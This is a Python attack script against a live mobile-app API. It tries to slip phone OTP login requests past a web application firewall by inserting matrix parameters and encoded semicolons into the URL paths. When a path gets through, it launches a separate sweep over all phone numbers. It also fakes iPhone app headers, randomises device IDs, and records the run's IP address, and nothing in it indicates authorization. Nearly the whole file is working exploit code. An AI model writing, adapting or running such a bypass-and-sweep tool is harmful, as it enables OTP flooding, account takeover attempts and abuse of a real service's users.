#!/usr/bin/env python3
"""R6 relay v2 (matrix-param WAF bypass, P228):
  1) control GET cms/countries ; control POST old /otp/request (expect 403 awselb)
  2) calibration GET /api/v2/auth/otp;x=1/request (expect 405 app-level)
  3) POST otp/request via matrix path candidates; if any reaches app level -> export
     OTP_REQ_PATH/OTP_VER_PATH and run sweep.py 0 1 1.1 (all phones).
  Output: out/otpprobe-<run_id>.jsonl  (last unnamed line = summary -> watcher otp_status).
"""
import json, time, uuid, urllib.request, urllib.error, os, subprocess, sys

BASE = "https://api.2bb2.io"
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"
APP = os.environ.get("APP_ID", "io.bb2.client")
PLAT = os.environ.get("PLATFORM", "ios")
PROBE_BODY = {"data": {"channel": "PHONE", "value": "+961 70 000123", "purpose": "LOGIN"}}

CANDS = [
    ("/api/v2/auth/otp;x=1/request", "/api/v2/auth/otp;x=1/verify", "semi_x1"),
    ("/api/v2/auth/otp;a=b/request", "/api/v2/auth/otp;a=b/verify", "semi_ab"),
    ("/api/v2/auth;x=1/otp/request", "/api/v2/auth;x=1/otp/verify", "semi_auth"),
    ("/api/v2/auth/otp%3Bx=1/request", "/api/v2/auth/otp%3Bx=1/verify", "pct3b"),
]

def call(method, path, body=None, timeout=25, base=None):
    h = {"X-App-Id": APP, "X-Country-Code": "LB", "X-Device-Id": str(uuid.uuid4()),
         "Client-Platform": PLAT, "X-App-Version": "3.2.1", "Accept": "application/json",
         "User-Agent": UA, "Accept-Language": "en-LB,en;q=0.9"}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    req = urllib.request.Request((base or BASE) + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        return e.code, e.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except Exception as e:
        return 0, str(e)[:200], round(time.time() - t0, 2)

def is_waf(code, resp):
    r = (resp or "").lstrip()
    return code == 403 and not r.startswith("{")

def main():
    os.makedirs("out", exist_ok=True)
    runid = os.environ.get("GITHUB_RUN_ID", "local")
    try: ip = urllib.request.urlopen("https://api.ipify.org", timeout=10).read().decode()
    except Exception: ip = "?"
    tsf = time.strftime("%FT%TZ", time.gmtime())
    pfile = "out/otpprobe-%s.jsonl" % runid
    def w(rec):
        rec = dict(rec, ip=ip, ts=tsf)
        with open(pfile, "a") as f: f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        print("PROBE", json.dumps(rec, ensure_ascii=False)[:320], flush=True)

    c, r, d = call("GET", "/api/v2/cms/countries")
    w({"name": "control_cms", "status": c, "resp": r[:300], "dt": d})
    c0, r0, d0 = call("POST", "/api/v2/auth/otp/request", PROBE_BODY)
    w({"name": "control_oldpath", "status": c0, "resp": r0[:300], "dt": d0})
    cg, rg, dg = call("GET", "/api/v2/auth/otp;x=1/request")
    w({"name": "calib_get_matrix", "status": cg, "resp": rg[:300], "dt": dg})
    time.sleep(1.0)

    chosen = None
    first = None
    for reqp, verp, label in CANDS:
        c, r, d = call("POST", reqp, PROBE_BODY)
        waf = is_waf(c, r)
        w({"name": "mtx_" + label, "status": c, "waf": waf, "resp": r[:400], "dt": d, "path": reqp})
        if first is None: first = (c, r, reqp, label)
        if c != 0 and not waf:
            chosen = (c, r, reqp, verp, label)
            break
        if not waf and c == 403:
            pass
        time.sleep(1.0)

    if chosen:
        c, r, reqp, verp, label = chosen
        w({"status": c, "path": reqp, "verify_path": verp, "bypass": label, "resp": r[:600]})
        print("MATRIX_OPEN -> running sweep via", label, c, flush=True)
        env = dict(os.environ, OTP_REQ_PATH=reqp, OTP_VER_PATH=verp)
        try:
            subprocess.run([sys.executable, "scripts/sweep.py", "0", "1", "1.1"], timeout=1800, env=env)
        except Exception as e:
            print("SWEEP_ERR", e, flush=True)
    else:
        c, r, reqp, label = first or (c0, r0, "/api/v2/auth/otp/request", "none")
        w({"status": c, "path": reqp, "bypass": None, "resp": (r or "")[:600]})
        print("MATRIX_CLOSED (all waf)", c, flush=True)
    print("CHECK50_DONE", flush=True)

if __name__ == "__main__":
    main()
